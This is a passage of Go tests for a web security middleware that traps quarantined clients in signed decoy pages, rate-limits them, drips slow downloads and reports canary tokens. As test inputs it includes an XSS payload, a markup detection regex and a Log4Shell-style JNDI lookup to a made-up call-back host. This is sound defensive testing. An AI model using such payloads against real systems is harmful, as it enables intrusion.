	sh, _ := mazeEngine(t, Options{}, nil, "observe", "go", nil)
	if !strings.Contains(string(mazeGet(sh, "/.env", mazeReq{}).body), mazePrefix(sh)) {
		t.Fatal("no link in observe")
	}
}

func TestMazeExpiredFutureAndOtherMethods(t *testing.T) {
	v := loadMazeVectors(t)
	sh, c := mazeEngine(t, Options{}, nil, "on", "go", nil)
	mazeQuarantine(sh, v.IP)
	signed := v.Wall - 7200
	link := mazePrefix(sh) + mazeTok(sh, 1, 0, "", "", 0)
	for _, m := range []string{"GET", "HEAD"} {
		if d := mazeGet(sh, link, mazeReq{method: m}); d.code != 200 {
			t.Fatalf("%s: %d", m, d.code)
		}
	}
	for _, m := range []string{"POST", "PUT", "DELETE", "OPTIONS"} {
		if d := mazeGet(sh, link, mazeReq{method: m}); d.code != 403 {
			t.Fatalf("%s: %d", m, d.code)
		}
	}
	for _, x := range []struct {
		wall int64
		want int
		why  string
	}{{signed + 86400, 200, "the last second"}, {signed + 86401, 403, "after 24 hours"}, {signed - 301, 403, "issued in the future"}, {signed - 300, 200, "five minutes of clock difference between workers"}} {
		c.wall = x.wall
		if d := mazeGet(sh, link, mazeReq{}); d.code != x.want {
			t.Errorf("%s: %d", x.why, d.code)
		}
	}
}

func TestMazeALinkUsedFromAnotherAddress(t *testing.T) {
	v := loadMazeVectors(t)
	h := newRuleServer(Options{Seed: v.Seed, Maze: "on"})
	sh := h.sh
	sh.mzWall = func() int64 { return v.Wall }
	if why := sh.mazeTry(v.section(nil), "on", "go", nil); why != "" {
		t.Fatal(why)
	}
	link := mazePrefix(sh) + mazeTok(sh, 1, 0, "", "", 0)
	if d := mazeGet(sh, link, mazeReq{ip: v.OtherIP}); d.code != 0 || sh.Stats().Quarantine.IPs != 0 || sh.Stats().Maze.Rotations != 1 {
		t.Fatalf("not quarantined: %d, %+v", d.code, sh.Stats().Maze)
	}
	mazeQuarantine(sh, v.OtherIP)
	if d := mazeGet(sh, link, mazeReq{ip: v.OtherIP}); d.code != 200 || sh.Stats().Maze.Rotations != 2 {
		t.Fatalf("quarantined too: %d", d.code)
	}
	told := 0
	for _, e := range h.events {
		if e.Type == "maze_rotate" {
			told++
			if e.IP != v.OtherIP {
				t.Fatalf("%+v", e)
			}
		}
	}
	if told != 1 {
		t.Fatalf("told %d times, want once per address in ten seconds", told)
	}
}

func TestMazeLimits(t *testing.T) {
	v := loadMazeVectors(t)
	with := func(local map[string]int, limits map[string]any, stack string) (*Shield, *mazeClock, string) {
		sh, c := mazeEngine(t, Options{MazeLimits: local}, v.section(map[string]any{"limits": limits}), "on", stack, nil)
		return sh, c, mazePrefix(sh)
	}
	// Per address and minute.
	sh, c, prefix := with(nil, map[string]any{"per_ip_min": 3.0}, "go")
	mazeQuarantine(sh, v.IP)
	mazeQuarantine(sh, v.OtherIP)
	link := prefix + mazeTok(sh, 1, 0, "", "", 0)
	for i := 0; i < 3; i++ {
		c.now += 1100 * time.Millisecond
		if d := mazeGet(sh, link, mazeReq{}); d.code != 200 {
			t.Fatalf("request %d: %d", i, d.code)
		}
	}
	c.now += 1100 * time.Millisecond
	if d := mazeGet(sh, link, mazeReq{}); d.code != 403 || sh.Stats().Maze.RefusedCap != 1 {
		t.Fatalf("the fourth in a minute: %d", d.code)
	}
	if d := mazeGet(sh, prefix+mazeTok(sh, 1, 0, v.OtherIP, "", 0), mazeReq{ip: v.OtherIP}); d.code != 200 {
		t.Fatal("another address has its own count")
	}
	c.now += time.Minute
	if d := mazeGet(sh, link, mazeReq{}); d.code != 200 {
		t.Fatal("a minute later")
	}
	// Per process and minute.
	sh, c, prefix = with(nil, map[string]any{"global_min": 5.0}, "go")
	ok := 0
	for i := 0; i < 8; i++ {
		ip := fmt.Sprintf("45.20.0.%d", i+1)
		mazeQuarantine(sh, ip)
		c.now += 1100 * time.Millisecond
		if mazeGet(sh, prefix+mazeTok(sh, 1, 0, ip, "", 0), mazeReq{ip: ip}).code == 200 {
			ok++
		}
	}
	if ok != 5 || sh.Stats().Maze.RefusedCap != 3 {
		t.Fatalf("per process: %d answered, %d refused", ok, sh.Stats().Maze.RefusedCap)
	}
	// Per process and second.
	sh, c, prefix = with(map[string]int{"per_ip_min": 120, "global_min": 6000}, map[string]any{"per_ip_min": 120.0, "global_min": 6000.0}, "go")
	ok = 0
	for i := 0; i < 300; i++ {
		ip := fmt.Sprintf("45.21.%d.%d", i>>6, (i&63)+1)
		mazeQuarantine(sh, ip)
		if mazeGet(sh, prefix+mazeTok(sh, 1, 0, ip, "", 0), mazeReq{ip: ip}).code == 200 {
			ok++
		}
	}
	if ok != 100 {
		t.Fatalf("%d pages started in one second, want 100 whatever the minute limit is", ok)
	}
	c.now += time.Second
	mazeQuarantine(sh, v.IP)
	if d := mazeGet(sh, prefix+mazeTok(sh, 1, 0, "", "", 0), mazeReq{}); d.code != 200 {
		t.Fatal("the next second")
	}
	// Per link (all pages reached from one decoy).
	sh, c, prefix = with(nil, map[string]any{"session_reqs": 4.0}, "go")
	mazeQuarantine(sh, v.IP)
	for i := 0; i < 4; i++ {
		c.now += 61 * time.Second
		if d := mazeGet(sh, prefix+mazeTok(sh, 2, i, "", "", 0), mazeReq{}); d.code != 200 {
			t.Fatalf("page %d of the link: %d", i, d.code)
		}
	}
	c.now += 61 * time.Second
	if d := mazeGet(sh, prefix+mazeTok(sh, 2, 5, "", "", 0), mazeReq{}); d.code != 403 {
		t.Fatal("the fifth page of one link")
	}
	if d := mazeGet(sh, prefix+mazeTok(sh, 2, 5, "", "00000001", 0), mazeReq{}); d.code != 200 {
		t.Fatal("another decoy link has its own count")
	}
	// The size of one answer.
	sh, _, prefix = with(nil, map[string]any{"max_bytes": 1024.0}, "go")
	mazeQuarantine(sh, v.IP)
	for _, p := range v.Expect.Pages {
		if p.Stack == "go" && !p.Stream && p.Layer == 2 && strings.HasPrefix(p.Body, `{"items":[{"k"`) {
			var whole, cut struct {
				Items []any `json:"items"`
			}
			page := mazeGet(sh, prefix+mazeTok(sh, 2, p.Cur, "", "", 0), mazeReq{}).body
			if len(page) > 1024 || len(page) < 300 || json.Unmarshal(page, &cut) != nil || json.Unmarshal([]byte(p.Body), &whole) != nil {
				t.Fatalf("%d bytes: a list is ended early, not cut in the middle:\n%s", len(page), page)
			}
			if len(whole.Items) != 64 || len(cut.Items) >= 64 {
				t.Fatalf("%d of %d items", len(cut.Items), len(whole.Items))
			}
			return
		}
	}
	t.Fatal("no long list in the vectors")
}

func TestMazeWhatIsCountedIsBounded(t *testing.T) {
	v := loadMazeVectors(t)
	sh, c := mazeEngine(t, Options{MazeLimits: map[string]int{"global_min": 6000}}, v.section(map[string]any{"limits": map[string]any{"global_min": 6000.0}}), "on", "go", nil)
	for i := 0; i < 5000; i++ {
		ip := fmt.Sprintf("45.%d.%d.%d", 30+(i>>14), (i>>6)&255, (i&63)+1)
		mazeHold(sh, ip)
		if i%90 == 0 {
			c.now += time.Second
		}
		mazeGet(sh, mazePrefix(sh)+mazeTok(sh, 1, 0, ip, fmt.Sprintf("%08x", i), 0), mazeReq{ip: ip})
	}
	sh.mz.mu.Lock()
	perIP, told := len(sh.mz.perIP), len(sh.mz.told)
	sh.mz.mu.Unlock()
	if perIP > 4096 || told > 1024 || sh.Stats().Maze.Sessions != 4096 {
		t.Fatalf("per address %d, told %d, links %d", perIP, told, sh.Stats().Maze.Sessions)
	}
}

// ---- the response ----------------------------------------------------------------------------------------------------

func mazeServe(sh *Shield, path, method string) (*httptest.ResponseRecorder, bool) {
	called := false
	w := httptest.NewRecorder()
	r := mkReq(mazeV.IP, path, "", nil)
	r.Method = method
	sh.Middleware(http.HandlerFunc(func(http.ResponseWriter, *http.Request) { called = true })).ServeHTTP(w, r)
	return w, called
}

func TestMazeAPageIsWrittenWithoutCallingTheApplication(t *testing.T) {
	v := loadMazeVectors(t)
	sh, _ := mazeEngine(t, Options{}, nil, "on", "node", nil)
	mazeQuarantine(sh, v.IP)
	for _, p := range v.Expect.Pages {
		if p.Stack != "node" || !p.Stream || !strings.HasPrefix(p.CT, "text/html") {
			continue
		}
		w, called := mazeServe(sh, v.Expect.Prefix+p.Token, "GET")
		h := w.Header()
		if called || w.Code != 200 || w.Body.String() != p.Body {
			t.Fatalf("called %v, %d:\n%s", called, w.Code, w.Body.String())
		}
		if h.Get("Cache-Control") != "private, no-store" || h.Get("X-Robots-Tag") != "noindex, nofollow" || h.Get("Content-Security-Policy") != "default-src 'none'" ||
			h.Get("X-Content-Type-Options") != "nosniff" || h.Get("Set-Cookie") != "" || h.Get("Location") != "" || h.Get("Content-Length") != fmt.Sprint(len(p.Body)) {
			t.Fatalf("headers %v", h)
		}
		w, _ = mazeServe(sh, v.Expect.Prefix+p.Token, "HEAD")
		if w.Code != 200 || w.Body.Len() != 0 {
			t.Fatalf("HEAD: %d, %d bytes", w.Code, w.Body.Len())
		}
		return
	}
	t.Fatal("no HTML page in the vectors")
}

func TestMazePagesAreTextAndLinksBackIntoThePages(t *testing.T) {
	v := loadMazeVectors(t)
	notice := `</p><script>alert(1)</script><img src=//x.example/a onerror=x> "' & {{7*7}} ${x}`
	escaped := mazeTextEsc.Replace(notice)
	markup := regexp.MustCompile(`(?i)<script|<img|<iframe|<link|<object|<embed|<form|<style|onerror|javascript:|http-equiv|src=`)
	attr := regexp.MustCompile(`(?:href|src|action)="([^"]*)"`)
	addr := regexp.MustCompile(`[a-z]+://[^\s"<]+`)
	fake := regexp.MustCompile(`^[a-z]+://[a-z]+:[a-z0-9]{4}_[0-9a-f]{32}@[a-z]+\.internal[:/]`)
	entity := regexp.MustCompile(`&#\d+;`)
	for _, stack := range []string{"node", "python", "go"} {
		sh, c := mazeEngine(t, Options{}, v.section(map[string]any{"notice": notice}), "on", stack, nil)
		mazeQuarantine(sh, v.IP)
		for layer := 1; layer <= 4; layer++ {
			for cur := 0; cur < 8; cur++ {
				c.now += 61 * time.Second
				d := mazeGet(sh, mazePrefix(sh)+mazeTok(sh, layer, cur, "", "", 0), mazeReq{noStream: true})
				if d.code != 200 {
					t.Fatalf("%s layer %d cursor %d: %d", stack, layer, cur, d.code)
				}
				b := string(d.body)
				if strings.HasPrefix(d.ct, "text/html") || strings.HasPrefix(d.ct, "application/xml") {
					// The notice is in the page as text: with it taken out, the fixed frame is all that is left of markup.
					if layer != 2 && !strings.Contains(b, escaped) {
						t.Fatalf("the notice is not in the page, escaped:\n%s", b)
					}
					if markup.MatchString(strings.ReplaceAll(b, escaped, "")) {
						t.Fatalf("markup in a page:\n%s", b)
					}
					for _, m := range attr.FindAllStringSubmatch(b, -1) {
						if !strings.HasPrefix(m[1], mazePrefix(sh)) {
							t.Fatalf("a link that leaves the pages: %s", m[1])
						}
					}
				}
				if strings.HasPrefix(d.ct, "application/json") {
					var x map[string]any
					if json.Unmarshal(d.body, &x) != nil {
						t.Fatalf("not JSON:\n%s", b)
					}
				}
				// Every address in a page is one of: a central address of the connected rule server, or a made-up internal name.
				text := entity.ReplaceAllString(strings.ReplaceAll(b, notice, ""), "")
				for _, m := range addr.FindAllString(text, -1) {
					if !strings.HasPrefix(m, "https://rules.example/c/tr1_") && !fake.MatchString(m) {
						t.Fatalf("an address in a page: %s", m)
					}
				}
			}
		}
	}
}

func mazeDripRow(t *testing.T) (string, int) {
	v := loadMazeVectors(t)
	for _, p := range v.Expect.Pages {
		if p.Stack == "go" && p.Stream && p.Drip != nil && strings.Contains(p.Disposition, "Made-Up.bin") {
			return v.Expect.Prefix + p.Token, p.Drip.Total
		}
	}
	t.Fatal("no slow download in the vectors")
	return "", 0
}

func TestMazeASlowDownloadOnePieceASecondThenTheEnd(t *testing.T) {
	v := loadMazeVectors(t)
	sh, c := mazeEngine(t, Options{}, nil, "on", "go", nil)
	mazeQuarantine(sh, v.IP)
	path, total := mazeDripRow(t)
	var waits []time.Duration
	var sizes []int
	var w *httptest.ResponseRecorder
	sh.mzSleep = func(_ context.Context, d time.Duration) bool {
		waits = append(waits, d)
		sizes = append(sizes, w.Body.Len())
		if sh.Stats().Maze.Active != 1 {
			t.Errorf("in progress: %d", sh.Stats().Maze.Active)
		}
		c.now += d
		return true
	}
	called := false
	w = httptest.NewRecorder()
	sh.Middleware(http.HandlerFunc(func(http.ResponseWriter, *http.Request) { called = true })).ServeHTTP(w, mkReq(v.IP, path+"/made-up.bin", "", nil))
	if called || w.Code != 200 || w.Header().Get("Content-Type") != "application/octet-stream" || w.Header().Get("Content-Disposition") != `attachment; filename="Made-Up.bin"` || w.Header().Get("Content-Length") != "" {
		t.Fatalf("called %v, %d, %v", called, w.Code, w.Header())
	}
	if !reflect.DeepEqual(waits, []time.Duration{time.Second, time.Second, time.Second}) || !reflect.DeepEqual(sizes, []int{64, 128, 192}) {
		t.Fatalf("waits %v after %v bytes: want the first piece at once, then one a second", waits, sizes)
	}
	var want string
	for _, p := range v.Expect.Pages {
		if p.Drip != nil && p.Stack == "go" && p.Stream && v.Expect.Prefix+p.Token == path {
			want = p.Drip.HeadHex
		}
	}
	if w.Body.Len() != total || hex.EncodeToString(w.Body.Bytes()[:70]) != want || !w.Flushed {
		t.Fatalf("%d bytes, flushed %v", w.Body.Len(), w.Flushed)
	}
	if st := sh.Stats().Maze; st.Active != 0 || st.Bytes != int64(total) {
		t.Fatalf("%+v", st)
	}
	// HEAD: headers only, nothing held.
	waits = nil
	hw, _ := mazeServe(sh, path, "HEAD")
	if hw.Code != 200 || hw.Body.Len() != 0 || len(waits) != 0 || sh.Stats().Maze.Active != 0 {
		t.Fatalf("HEAD: %d, %d bytes, %d waits", hw.Code, hw.Body.Len(), len(waits))
	}
}

func TestMazeASlowDownloadAsManyAtOnceAsTheLimitSays(t *testing.T) {
	v := loadMazeVectors(t)
	sh, _ := mazeEngine(t, Options{}, nil, "on", "go", nil) // conc: 2 in the shared section
	mazeQuarantine(sh, v.IP)
	path, total := mazeDripRow(t)
	inside := make(chan struct{}, 4)
	release := make(chan struct{})
	sh.mzSleep = func(ctx context.Context, _ time.Duration) bool {
		inside <- struct{}{}
		<-release
		return true
	}
	app := http.HandlerFunc(func(http.ResponseWriter, *http.Request) {})
	var wg sync.WaitGroup
	recs := []*httptest.ResponseRecorder{httptest.NewRecorder(), httptest.NewRecorder()}
	for _, w := range recs {
		wg.Add(1)
		go func(w *httptest.ResponseRecorder) {
			defer wg.Done()
			sh.Middleware(app).ServeHTTP(w, mkReq(v.IP, path, "", nil))
		}(w)
	}
	<-inside
	<-inside
	if sh.Stats().Maze.Active != 2 {
		t.Fatalf("in progress: %d", sh.Stats().Maze.Active)
	}
	third, _ := mazeServe(sh, path, "GET")
	if third.Code != 403 || third.Body.String() != string(sh.forbidden.body) || sh.Stats().Maze.RefusedCap != 1 {
		t.Fatalf("the third at once: %d %q", third.Code, third.Body.String())
	}
	// Pages that are not slow downloads are still answered.
	if d := mazeGet(sh, v.Expect.Prefix+mazeTok(sh, 1, 0, "", "", 0), mazeReq{}); d.code != 200 {
		t.Fatalf("an ordinary page: %d", d.code)
	}
	close(release)
	wg.Wait()
	if sh.Stats().Maze.Active != 0 || recs[0].Body.Len() != total || recs[1].Body.Len() != total {
		t.Fatalf("in progress %d, %d and %d bytes", sh.Stats().Maze.Active, recs[0].Body.Len(), recs[1].Body.Len())
	}
	sh.mzSleep = func(context.Context, time.Duration) bool { return true }
	if again, _ := mazeServe(sh, path, "GET"); again.Code != 200 {
		t.Fatalf("after the others ended: %d", again.Code)
	}
}

type failingWriter struct {
	http.ResponseWriter
	after, n int
}

func (w *failingWriter) Write(p []byte) (int, error) {
	if w.n++; w.n > w.after {
		return 0, errors.New("connection reset")
	}
	return w.ResponseWriter.Write(p)
}

func TestMazeASlowDownloadEndsWhenTheClientIsGone(t *testing.T) {
	v := loadMazeVectors(t)
	sh, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	mazeQuarantine(sh, v.IP)
	path, _ := mazeDripRow(t)
	app := http.HandlerFunc(func(http.ResponseWriter, *http.Request) {})
	before := runtime.NumGoroutine()
	// The request's context ends (the client closed the connection, or the server is shutting down): the real wait
	// returns at once, and nothing more is written.
	ctx, cancel := context.WithCancel(context.Background())
	w := httptest.NewRecorder()
	done := make(chan struct{})
	t0 := time.Now()
	go func() {
		defer close(done)
		sh.Middleware(app).ServeHTTP(w, mkReq(v.IP, path, "", nil).WithContext(ctx))
	}()
	for i := 0; i < 200 && sh.Stats().Maze.Active == 0; i++ {
		time.Sleep(time.Millisecond)
	}
	cancel()
	<-done
	if took := time.Since(t0); took > 900*time.Millisecond || w.Body.Len() != 64 || sh.Stats().Maze.Active != 0 {
		t.Fatalf("took %v, %d bytes, in progress %d", took, w.Body.Len(), sh.Stats().Maze.Active)
	}
	// A write that fails (the connection is gone, or the write deadline passed for a client that does not read).
	fw := &failingWriter{ResponseWriter: httptest.NewRecorder(), after: 2}
	waits := 0
	sh.mzSleep = func(context.Context, time.Duration) bool { waits++; return true }
	sh.Middleware(app).ServeHTTP(fw, mkReq(v.IP, path, "", nil))
	if waits != 2 || sh.Stats().Maze.Active != 0 {
		t.Fatalf("%d waits after a failed write, in progress %d", waits, sh.Stats().Maze.Active)
	}
	// The time limit, where the server cannot set a write deadline: the loop ends by the clock.
	sh2, c2 := mazeEngine(t, Options{}, nil, "on", "go", nil)
	mazeQuarantine(sh2, v.IP)
	sh2.mzSleep = func(_ context.Context, d time.Duration) bool { c2.now += 10 * time.Second; return true }
	w2 := httptest.NewRecorder()
	sh2.Middleware(app).ServeHTTP(w2, mkReq(v.IP, path, "", nil))
	if w2.Body.Len() != 64 || sh2.Stats().Maze.Active != 0 {
		t.Fatalf("%d bytes after the time limit", w2.Body.Len())
	}
	time.Sleep(20 * time.Millisecond)
	if after := runtime.NumGoroutine(); after > before {
		t.Fatalf("goroutines: %d before, %d after", before, after)
	}
	if !sleepCtx(context.Background(), time.Millisecond) || sleepCtx(ctx, time.Hour) {
		t.Fatal("the wait does not follow its context")
	}
}

func TestMazeNoSlowDownloadWhereItsTimeIsZero(t *testing.T) {
	v := loadMazeVectors(t)
	path, _ := mazeDripRow(t)
	zero, _ := mazeEngine(t, Options{}, v.section(map[string]any{"limits": map[string]any{"drip_ms": 0.0}}), "on", "go", nil)
	mazeQuarantine(zero, v.IP)
	w, _ := mazeServe(zero, path, "GET")
	if w.Code != 200 || w.Header().Get("Content-Disposition") != "" || w.Header().Get("Content-Length") == "" || w.Body.Len() < 20 {
		t.Fatalf("%d %v", w.Code, w.Header())
	}
}

func TestMazeManyRequestsAtOnce(t *testing.T) {
	// Run with -race: pages, refusals, slow downloads and policy changes from many goroutines.
	v := loadMazeVectors(t)
	sh, _ := mazeEngine(t, Options{MazeLimits: map[string]int{"global_min": 6000, "per_ip_min": 120}}, v.section(map[string]any{"limits": map[string]any{"global_min": 6000.0, "per_ip_min": 120.0, "conc": 2.0, "drip_ms": 4000.0, "drip_bps": 64.0}}), "on", "go", nil)
	sh.mzClock = func() time.Duration { return time.Duration(time.Now().UnixNano()) }
	sh.mzSleep = func(context.Context, time.Duration) bool { return true }
	path, _ := mazeDripRow(t)
	app := http.HandlerFunc(func(http.ResponseWriter, *http.Request) {})
	section := v.section(nil)
	var wg sync.WaitGroup
	for g := 0; g < 16; g++ {
		wg.Add(1)
		go func(g int) {
			defer wg.Done()
			ip := fmt.Sprintf("45.60.%d.7", g)
			mazeQuarantine(sh, ip)
			for i := 0; i < 200; i++ {
				p := v.Expect.Prefix + mazeTok(sh, 1+i%3, i, ip, "", 0)
				if i%10 == 0 {
					p = path
				}
				sh.Middleware(app).ServeHTTP(httptest.NewRecorder(), mkReq(ip, p, "", nil))
				if g == 0 && i%50 == 0 {
					sec, _ := validateMaze(section, 0)
					sh.mazeApply(sec.(*MazeSection))
					_ = sh.Stats()
				}
			}
		}(g)
	}
	wg.Wait()
	if st := sh.Stats().Maze; st.Active != 0 || st.Served == 0 {
		t.Fatalf("%+v", st)
	}
}

// ---- what is reported ------------------------------------------------------------------------------------------------

var mazeRev = 10

func mazePolicyDoc(policy map[string]any) map[string]any {
	mazeRev++
	p := map[string]any{"rev": mazeRev}
	for k, x := range policy {
		p[k] = x
	}
	return map[string]any{"version": fmt.Sprintf("v%d", mazeRev), "seq": 1000 + mazeRev, "ent": map[string]any{"plan": "ultra", "features": []string{"maze", "chain"}}, "policy": p}
}

func mazeServer(t *testing.T, o Options) *ruleServer {
	v := loadMazeVectors(t)
	o.Seed = v.Seed
	h := newRuleServer(o)
	h.sh.events = make(chan eventItem, 256)
	h.sh.mzWall = func() int64 { return v.Wall }
	return h
}

func mazeSent(h *ruleServer, kind string) []eventItem {
	var out []eventItem
	for {
		select {
		case ev := <-h.sh.events:
			if kind == "" || ev.kind == kind {
				out = append(out, ev)
			}
		default:
			return out
		}
	}
}

func TestMazeASignedPolicyPutsItInForceAndTakesItAway(t *testing.T) {
	v := loadMazeVectors(t)
	h := mazeServer(t, Options{Maze: "on"})
	sh := h.sh
	sh.RefreshNow()
	if h.listCaps[0] != "p2;fleet1;maze1;chain1;usage1;td1" || sh.Stats().Maze.Mode != "off" {
		t.Fatalf("caps %q, mode %q", h.listCaps[0], sh.Stats().Maze.Mode)
	}
	h.set(func() { h.doc = mazePolicyDoc(map[string]any{"maze": v.section(nil), "chain": v.Chain}) })
	if !sh.RefreshNow() {
		t.Fatal("refresh failed")
	}
	st := sh.Stats()
	sections := append([]string{}, st.Cloud.Policy.Sections...)
	sort.Strings(sections)
	if st.Maze.Mode != "on" || st.Maze.Templates != 18 || !st.Chain.Active || st.Chain.Suffixes != 2 || !reflect.DeepEqual(sections, []string{"chain", "maze"}) {
		t.Fatalf("%+v %+v %v", st.Maze, st.Chain, sections)
	}
	link := mazeEnter(sh, v.IP)
	if d := mazeGet(sh, link, mazeReq{}); d.code != 200 {
		t.Fatalf("the page behind the decoy link: %d", d.code)
	}
	// A section that fails a check: off, and said so.
	h.set(func() {
		h.doc = mazePolicyDoc(map[string]any{"maze": v.section(map[string]any{"words": []any{"Aa"}}), "chain": v.Chain})
	})
	sh.RefreshNow()
	if sh.Stats().Maze.Mode != "off" || sh.Stats().Cloud.Policy.Rejected["maze"] != "bad_words" || mazeGet(sh, link, mazeReq{}).code != 403 {
		t.Fatalf("%+v", sh.Stats().Cloud.Policy)
	}
	// Back, then withdrawn.
	h.set(func() { h.doc = mazePolicyDoc(map[string]any{"maze": v.section(nil)}) })
	sh.RefreshNow()
	if sh.Stats().Maze.Mode != "on" || sh.Stats().Chain.Active {
		t.Fatal("not back in force, or the chain section stayed")
	}
	h.set(func() { h.doc = mazePolicyDoc(nil) })
	sh.RefreshNow()
	if sh.Stats().Maze.Mode != "off" || mazeGet(sh, link, mazeReq{}).code != 403 {
		t.Fatal("still in force after it was withdrawn")
	}
	// Unsigned.
	u := mazeServer(t, Options{Maze: "on"})
	u.set(func() { u.sign = false; u.doc = mazePolicyDoc(map[string]any{"maze": v.section(nil)}) })
	u.sh.RefreshNow()
	if u.sh.Stats().Maze.Mode != "off" {
		t.Fatal("an unsigned policy came into force")
	}
}

func TestMazeAStepPerAddressInTenSecondsAndWholeNumbersInUsage(t *testing.T) {
	v := loadMazeVectors(t)
	h := mazeServer(t, Options{Maze: "on"})
	sh := h.sh
	c := &mazeClock{now: 5 * time.Second}
	sh.mzClock = func() time.Duration { return c.now }
	h.set(func() { h.doc = mazePolicyDoc(map[string]any{"maze": v.section(nil)}) })
	sh.RefreshNow()
	prefix := mazePrefix(sh)
	link := mazeEnter(sh, v.IP)
	var size int64
	for _, d := range mazeWalk(sh, c, link, 4, v.IP) {
		size += int64(len(d.body))
	}
	all := mazeSent(h, "")
	var steps []eventItem
	for _, ev := range all {
		if ev.kind == "maze_step" {
			steps = append(steps, ev)
		}
		raw, _ := json.Marshal(ev.detail)
		if text := string(raw) + ev.path; strings.Contains(text, prefix) || strings.Contains(text, "NOTICE") || strings.Contains(text, link[len(prefix):len(prefix)+20]) {
			t.Fatalf("a page, a path or a link in a report: %s", text)
		}
	}
	if len(steps) != 1 || steps[0].ip != v.IP {
		t.Fatalf("%d reports, want one per address in ten seconds", len(steps))
	}
	d := steps[0].detail
	keys := []string{}
	for k := range d {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	if !reflect.DeepEqual(keys, []string{"b", "layer", "n", "narrow", "orig", "s", "sid"}) || d["orig"] != v.Expect.Orig || !regexp.MustCompile(`^[0-9a-f]{8}$`).MatchString(d["sid"].(string)) ||
		d["n"] != int64(1) || d["layer"] != 1 || d["s"] != int64(0) || d["narrow"] != false {
		t.Fatalf("%v", d)
	}
	told := 0
	for _, e := range h.events {
		if e.Type == "maze_step" {
			told++
			if e.IP != v.IP || e.Status != 1 || e.N != 1 {
				t.Fatalf("%+v", e)
			}
		}
	}
	if told != 1 {
		t.Fatalf("told %d times", told)
	}
	// Usage.
	c.now += 61 * time.Second
	for i := 0; i < 40; i++ {
		mazeGet(sh, link, mazeReq{})
	}
	sh.usageFlush()
	u := h.usage[len(h.usage)-1]
	m, _ := u["maze"].(map[string]any)
	if len(m) != 3 || m["served"] != 34.0 || m["refused_cap"] != 10.0 || m["bytes"].(float64) < float64(size) {
		t.Fatalf("usage %v (four pages, then the per-address limit of a minute)", m)
	}
	if !regexp.MustCompile(`"maze":\{"bytes":\d+,"refused_cap":\d+,"served":\d+\}`).MatchString(u["_raw"].(string)) {
		t.Fatalf("not whole numbers: %s", u["_raw"])
	}
	n := len(h.usage)
	mazeGet(sh, "/ordinary", mazeReq{ip: "45.9.9.1"})
	sh.cRequests.Add(1)
	sh.usageFlush()
	if len(h.usage) != n+1 || h.usage[n]["maze"] != nil {
		t.Fatalf("counted twice: %v", h.usage[len(h.usage)-1])
	}
	// Observe: the report says so.
	h.set(func() { h.doc = mazePolicyDoc(map[string]any{"maze": v.section(map[string]any{"mode": "observe"})}) })
	sh.RefreshNow()
	mazeSent(h, "")
	mazeQuarantine(sh, v.OtherIP)
	mazeGet(sh, prefix+mazeTok(sh, 2, 0, v.OtherIP, "", 0), mazeReq{ip: v.OtherIP})
	obs := mazeSent(h, "maze_step")
	if len(obs) != 1 || obs[0].ip != v.OtherIP || obs[0].detail["mode"] != "observe" {
		t.Fatalf("%+v", obs)
	}
}

func TestMazeWithTheChainSectionAReturnedCanarySaysWhomItWasGivenTo(t *testing.T) {
	v := loadMazeVectors(t)
	h := mazeServer(t, Options{})
	sh := h.sh
	worker := NewWithOptions(Options{Seed: v.Seed}) // another process with the same seed, nothing in force
	h.set(func() { h.doc = mazePolicyDoc(map[string]any{"chain": v.Chain}) })
	sh.RefreshNow()
	if !sh.Stats().Chain.Active {
		t.Fatal("the chain section is not in force")
	}
	c2 := sh.MintCanary(v.IP, "/.env")
	if c2 != v.Expect.Canary.Second["decoy"] {
		t.Fatalf("canary %s", c2)
	}
	last := func(kind string) eventItem {
		t.Helper()
		got := mazeSent(h, kind)
		if len(got) == 0 {
			t.Fatalf("no %s report", kind)
		}
		return got[len(got)-1]
	}
	mazeGet(sh, "/api/x", mazeReq{ip: v.OtherIP, headers: map[string]string{"Authorization": "Bearer " + c2}})
	if trip := last("canary_trip"); trip.ip != v.OtherIP || trip.extra["orig"] != v.Expect.Orig || trip.extra["kind"] != "decoy" {
		t.Fatalf("%+v", trip)
	}
	// First form, handed out by another worker: no table, no mark — and no guess.
	mazeGet(sh, "/api/x", mazeReq{ip: "45.9.0.1", headers: map[string]string{"Authorization": "Bearer " + worker.MintCanary(v.IP, "/.env")}})
	if trip := last("canary_trip"); trip.ip != "45.9.0.1" || trip.extra["orig"] != nil || trip.extra["kind"] != nil {
		t.Fatalf("%+v", trip)
	}
	// A canary that replaced a value in a response, and one from a follow-up page.
	mazeGet(sh, "/api/x", mazeReq{ip: "45.9.0.2", headers: map[string]string{"X-Api-Key": sh.MintCanary(v.IP, "dlp")}})
	if trip := last("canary_trip"); trip.extra["orig"] != v.Expect.Orig || trip.extra["kind"] != "dlp" || trip.trap != "dlp" {
		t.Fatalf("%+v", trip)
	}
	mazeGet(sh, "/api/x", mazeReq{ip: "45.9.0.3", headers: map[string]string{"Authorization": "Bearer " + v.Expect.Canary.Second["maze"]}})
	if trip := last("canary_trip"); trip.extra["orig"] != v.Expect.Orig || trip.extra["kind"] != "maze" {
		t.Fatalf("%+v", trip)
	}
	// In a URL, sent by a tool: reported, nobody quarantined. Sent by a browser, or in a cookie: not reported.
	before := sh.Stats().Quarantine.IPs
	mazeGet(sh, "/api/x", mazeReq{ip: "45.9.0.4", query: "k=" + c2})
	mazeGet(sh, "/api/x", mazeReq{ip: "45.9.0.5", query: "k=" + c2, headers: map[string]string{"Sec-Fetch-Site": "cross-site"}})
	mazeGet(sh, "/api/x", mazeReq{ip: "45.9.0.6", headers: map[string]string{"Cookie": "k=" + c2}})
	seen := mazeSent(h, "canary_seen")
	if len(seen) != 1 || seen[0].ip != "45.9.0.4" || seen[0].extra["orig"] != v.Expect.Orig || seen[0].extra["kind"] != "decoy" || seen[0].extra["where"] != "url" || sh.Stats().Quarantine.IPs != before {
		t.Fatalf("%+v", seen)
	}
	// The call-back host of an attack request, only where a rule acted.
	q := url.QueryEscape("${jndi:ldap://cb.zz-made-up.example/a}")
	mazeGet(sh, "/.env", mazeReq{ip: "45.9.0.7", query: "x=" + q})
	mazeGet(sh, "/ordinary", mazeReq{ip: "45.9.0.8", query: "x=" + q})
	all := mazeSent(h, "")
	var hit *eventItem
	for i := range all {
		if all[i].ip == "45.9.0.8" {
			t.Fatal("an ordinary request was read for hosts")
		}
		if all[i].kind == "decoy_hit" {
			hit = &all[i]
		}
	}
	if hit == nil || !reflect.DeepEqual(hit.extra["cb"], map[string]string{"h": "cb.zz-made-up.example", "k": "jndi"}) || sh.Stats().Chain.Callbacks != 1 {
		t.Fatalf("%+v", hit)
	}
